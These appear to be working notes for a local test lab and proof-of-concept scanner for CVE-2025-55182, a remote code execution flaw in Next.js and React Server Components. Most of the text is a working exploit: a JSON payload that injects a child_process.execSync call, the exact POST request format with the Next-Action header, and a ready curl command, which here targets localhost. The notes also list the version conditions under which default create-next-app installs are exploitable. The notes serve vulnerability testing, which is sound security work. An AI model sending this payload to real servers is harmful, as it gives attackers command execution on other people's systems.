# CVE-2025-55182 Test Application Notes

## Current Status

**Test App**: Built with Next.js 15.3.2 (vulnerable version) + React 19.1.0 (vulnerable version)

**PoC Script**: Updated with real exploit payload structure from NotebookLM research

## Key Findings from NotebookLM Research

### Exploit Payload Structure (VALIDATED)
```json
{
  "0": {
    "status": "resolved_model",
    "reason": -1,
    "_response": {
      "_prefix": "require('child_process').execSync(`COMMAND`);//",
      "_formData": {"get": "$1:then:constructor"}
    },
    "then": "$1:then",
    "value": '{"then":"$B"}'
  },
  "1": "$@0"
}
```

### HTTP Request Format
- **Method**: POST
- **Content-Type**: `multipart/form-data`
- **Required Header**: `Next-Action: <any value>`
- **Target Endpoint**: `/` (root path) or `/_rsc` or `/_next/` routes
- **Payload Format**: Form fields where field name = chunk ID, value = JSON chunk

### Vulnerable App Requirements
- Next.js App Router (app/ directory)
- At least one page with default export
- React Server Components enabled (default in App Router)
- NO custom Server Actions required - just having RSC is enough

## Testing Steps

### 1. Manual Test with curl
```bash
curl -v -X POST "http://localhost:3000/" \
  -H "Next-Action: test" \
  -F '0={"status":"resolved_model","reason":-1,"_response":{"_prefix":"echo test > /tmp/test.txt;//","_formData":{"get":"$1:then:constructor"}},"then":"$1:then","value":"{\"then\":\"$B\"}"}' \
  -F '1="$@0"'
```

### 2. Verify Exploitation
```bash
docker exec react2shell-test cat /tmp/test.txt
```

### 3. Test with PoC Script
```bash
cd react2shell-scanner
python3 cli.py --method read-file http://localhost:3000 /tmp/test.txt --verbose
```

## Next Steps

1. Update PoC script endpoint detection to try `/` first
2. Test manually with curl to verify payload format
3. Check if production build vs dev mode makes a difference
4. Verify the exploit actually works before declaring success

## References

- NotebookLM Notebook: "CVE-2025-55182 React2Shell Research"
- Validated payload structure from security research
- Exploit works on default create-next-app installations
